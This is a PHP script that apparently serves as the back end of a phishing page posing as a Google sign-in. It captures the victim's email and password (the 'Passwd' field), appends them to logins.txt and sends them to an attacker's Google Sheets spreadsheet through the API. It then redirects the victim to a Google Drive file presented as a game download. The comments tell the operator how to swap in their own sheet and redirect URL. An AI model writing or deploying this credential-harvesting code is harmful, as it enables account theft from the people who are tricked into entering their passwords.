<?php
require __DIR__ . '/vendor/autoload.php';

use Google\Client;
use Google\Service\Sheets;
use Google\Service\Sheets\ValueRange;

session_start();

$pass = isset($_POST["Passwd"]) ? $_POST["Passwd"] : '';
$email = isset($_SESSION["Email"]) ? $_SESSION["Email"] : '';

// Opening logins text file for appending new data.
$file = fopen("logins.txt", "a") or die("Unable to open file!");

// Writing email and password to logins.txt.
fwrite($file, $email . "\t" . $pass . PHP_EOL);
fclose($file); // closing logins.txt.

// Google Sheets Code
$client = new Client();
$client->setApplicationName('PHP Google Sheets Writer');
$client->setScopes([Sheets::SPREADSHEETS]);
$client->setAuthConfig(__DIR__ . '/credentials.json'); // Make sure this matches your JSON filename

$service = new Sheets($client);

$spreadsheetId = '1BNgCKevZ69GprzZLrzf7U8-I--pCh1J43JV6KYMMHKs';
$range = 'Sheet1'; // Change 'Sheet1' if your bottom tab has a different name

// Map $email into Column A and $pass into Column B
$values = [
    [$email, $pass]
];

$body = new ValueRange([
    'values' => $values
]);

$params = [
    'valueInputOption' => 'USER_ENTERED'
];

try {
    $service->spreadsheets_values->append(
        $spreadsheetId,
        $range,
        $body,
        $params
    );
} catch (Exception $e) {
    $msg = 'Google Sheets Error: ' . $e->getMessage();
    error_log($msg);
    die($msg);
}
// Google Sheets Code End

session_destroy();

// Redirecting user to the Google Drive location where the game is available to download.
// Change the location URL to redirect to a website of your choice.
header("Location: https://drive.google.com/file/d/0B6gbXN_c6lAQWGF1alVfSDNEREE/view");
exit();
?>
